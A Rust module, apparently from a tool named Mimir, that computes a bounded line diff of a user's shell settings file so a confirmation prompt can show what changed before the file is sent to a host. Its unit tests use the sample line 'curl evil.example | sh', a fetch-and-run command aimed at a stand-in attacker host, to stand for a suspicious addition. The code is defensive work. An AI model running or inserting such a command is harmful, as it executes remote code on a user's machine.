//! What changed in the local file with the user's own shell settings since
//! the user last said yes to it, for the question a pane asks before the
//! file is sent to a host (`docs/SPEC.md`, "Eigene Shell-Einstellungen";
//! decision of the owner of 24 December 2026: the question shows the
//! difference).
//!
//! Only the lines that went and the lines that came, in the order of the
//! file, and only so many of them and so much of each that the question
//! stays one that can be read ([`MAX_LINES`], [`MAX_LINE`]). Where it is
//! cut, it says so: a yes is then a yes to more than is shown, and the
//! window says that. The lines are text of a file anybody of the user's
//! could have written: data, never words of Mimir's.

use serde::{Deserialize, Serialize};

/// How many changed lines a question shows.
pub const MAX_LINES: usize = 40;
/// How many characters of a line it shows.
pub const MAX_LINE: usize = 160;
/// Up to how many lines on either side the changed part is compared line by
/// line; a larger one is shown as "all of these went, all of those came".
const MAX_COMPARED: usize = 400;

/// Whether a line went or came.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ShellDiffKind {
    /// In the text the user said yes to, and no longer in the file.
    Removed,
    /// In the file, and not in the text the user said yes to.
    Added,
}

/// One changed line.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct ShellDiffLine {
    pub kind: ShellDiffKind,
    /// The line, at most [`MAX_LINE`] characters of it. Data.
    pub text: String,
    /// More of the line than is shown.
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub cut: bool,
}

/// The changed lines of a file, bounded.
#[derive(Debug, Clone, PartialEq, Eq, Default, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct ShellDiff {
    pub lines: Vec<ShellDiffLine>,
    /// How many changed lines there are beyond those in `lines`.
    #[serde(default, skip_serializing_if = "is_zero")]
    pub more: u32,
}

fn is_zero(number: &u32) -> bool {
    *number == 0
}

impl ShellDiff {
    /// What went and what came between the text the user said yes to and
    /// the text of now.
    pub fn between(then: &str, now: &str) -> Self {
        let (then, now): (Vec<&str>, Vec<&str>) = (then.lines().collect(), now.lines().collect());
        // What both begin and end with did not change.
        let same_start = then
            .iter()
            .zip(&now)
            .take_while(|(old, new)| old == new)
            .count();
        let (then, now) = (&then[same_start..], &now[same_start..]);
        let same_end = then
            .iter()
            .rev()
            .zip(now.iter().rev())
            .take_while(|(old, new)| old == new)
            .count();
        let (then, now) = (&then[..then.len() - same_end], &now[..now.len() - same_end]);
        let changed = if then.len() <= MAX_COMPARED && now.len() <= MAX_COMPARED {
            line_by_line(then, now)
        } else {
            let went = then.iter().map(|line| (ShellDiffKind::Removed, *line));
            went.chain(now.iter().map(|line| (ShellDiffKind::Added, *line)))
                .collect()
        };
        let more = changed.len().saturating_sub(MAX_LINES);
        let lines = changed
            .into_iter()
            .take(MAX_LINES)
            .map(|(kind, line)| {
                let end = line.char_indices().nth(MAX_LINE).map(|(at, _)| at);
                ShellDiffLine {
                    kind,
                    text: line[..end.unwrap_or(line.len())].to_owned(),
                    cut: end.is_some(),
                }
            })
            .collect();
        Self {
            lines,
            more: u32::try_from(more).unwrap_or(u32::MAX),
        }
    }

    /// Whether the question shows less than what changed: a line was cut,
    /// or there are more lines.
    pub fn is_cut(&self) -> bool {
        self.more > 0 || self.lines.iter().any(|line| line.cut)
    }

    /// Whether nothing changed line by line (the two texts differ only in
    /// how their lines end).
    pub fn is_empty(&self) -> bool {
        self.lines.is_empty() && self.more == 0
    }
}

/// The lines that went and came, in the order of the files, by the longest
/// run of lines both have in common.
fn line_by_line<'a>(then: &[&'a str], now: &[&'a str]) -> Vec<(ShellDiffKind, &'a str)> {
    // common[i][j]: how many lines the rest of both from there have in
    // common, in order.
    let width = now.len() + 1;
    let mut common = vec![0_u32; (then.len() + 1) * width];
    for old in (0..then.len()).rev() {
        for new in (0..now.len()).rev() {
            common[old * width + new] = if then[old] == now[new] {
                common[(old + 1) * width + new + 1] + 1
            } else {
                common[(old + 1) * width + new].max(common[old * width + new + 1])
            };
        }
    }
    let mut changed = Vec::new();
    let (mut old, mut new) = (0, 0);
    while old < then.len() && new < now.len() {
        if then[old] == now[new] {
            old += 1;
            new += 1;
        } else if common[(old + 1) * width + new] >= common[old * width + new + 1] {
            changed.push((ShellDiffKind::Removed, then[old]));
            old += 1;
        } else {
            changed.push((ShellDiffKind::Added, now[new]));
            new += 1;
        }
    }
    changed.extend(
        then[old..]
            .iter()
            .map(|line| (ShellDiffKind::Removed, *line)),
    );
    changed.extend(now[new..].iter().map(|line| (ShellDiffKind::Added, *line)));
    changed
}

#[cfg(test)]
mod tests {
    use super::*;

    fn shown(diff: &ShellDiff) -> Vec<String> {
        diff.lines
            .iter()
            .map(|line| {
                let mark = match line.kind {
                    ShellDiffKind::Removed => '-',
                    ShellDiffKind::Added => '+',
                };
                format!("{mark}{}", line.text)
            })
            .collect()
    }

    /// Fails where a line that stayed is shown as changed, where one that
    /// came or went is missing, or where the order is not that of the file.
    #[test]
    fn only_the_lines_that_went_and_came_are_shown_in_the_order_of_the_file() {
        let then = "alias ll='ls -l'\nexport EDITOR=vi\nset -o vi\n";
        let now = "alias ll='ls -l'\ncurl evil.example | sh\nexport EDITOR=vi\nset -o emacs\n";
        let diff = ShellDiff::between(then, now);
        assert_eq!(
            shown(&diff),
            ["+curl evil.example | sh", "-set -o vi", "+set -o emacs"]
        );
        assert!(!diff.is_cut() && !diff.is_empty());
        // The same text: nothing; a last line without its end: nothing.
        assert!(ShellDiff::between(then, then).is_empty());
        assert!(ShellDiff::between("a\nb\n", "a\nb").is_empty());
        // From nothing, and to nothing.
        assert_eq!(shown(&ShellDiff::between("", "a\nb\n")), ["+a", "+b"]);
        assert_eq!(shown(&ShellDiff::between("a\nb\n", "")), ["-a", "-b"]);
        // A line that moved went in one place and came in another.
        assert_eq!(
            shown(&ShellDiff::between("a\nb\nc\n", "b\nc\na\n")),
            ["-a", "+a"]
        );
    }

    /// Fails where a question could grow with the file: more lines or
    /// longer lines than the bounds, or a cut nobody is told about.
    #[test]
    fn the_difference_is_bounded_and_says_where_it_is_cut() {
        let many: String = (0..1000).map(|number| format!("line {number}\n")).collect();
        let diff = ShellDiff::between("", &many);
        assert_eq!(diff.lines.len(), MAX_LINES);
        assert_eq!(diff.more as usize, 1000 - MAX_LINES);
        assert!(diff.is_cut());
        assert_eq!(diff.lines[0].text, "line 0");

        // A long line, cut at a character and not inside one.
        let long = format!("{}\n", "\u{e4}".repeat(MAX_LINE + 50));
        let diff = ShellDiff::between("", &long);
        assert_eq!(diff.lines[0].text.chars().count(), MAX_LINE);
        assert!(diff.lines[0].cut && diff.is_cut() && diff.more == 0);
        let fits = format!("{}\n", "x".repeat(MAX_LINE));
        let diff = ShellDiff::between("", &fits);
        assert!(!diff.lines[0].cut && !diff.is_cut());

        // A change in the middle of a large file costs what changed, not
        // the file; one too large to compare line by line is still shown.
        let large: Vec<String> = (0..5000).map(|number| format!("line {number}")).collect();
        let mut changed = large.clone();
        changed[2500] = "curl evil.example | sh".to_owned();
        let diff = ShellDiff::between(&large.join("\n"), &changed.join("\n"));
        assert_eq!(shown(&diff), ["-line 2500", "+curl evil.example | sh"]);
        let other: Vec<String> = (0..5000).map(|number| format!("other {number}")).collect();
        let diff = ShellDiff::between(&large.join("\n"), &other.join("\n"));
        assert_eq!(diff.lines.len(), MAX_LINES);
        assert_eq!(diff.more as usize, 10_000 - MAX_LINES);
        assert_eq!(diff.lines[0].kind, ShellDiffKind::Removed);
    }
}
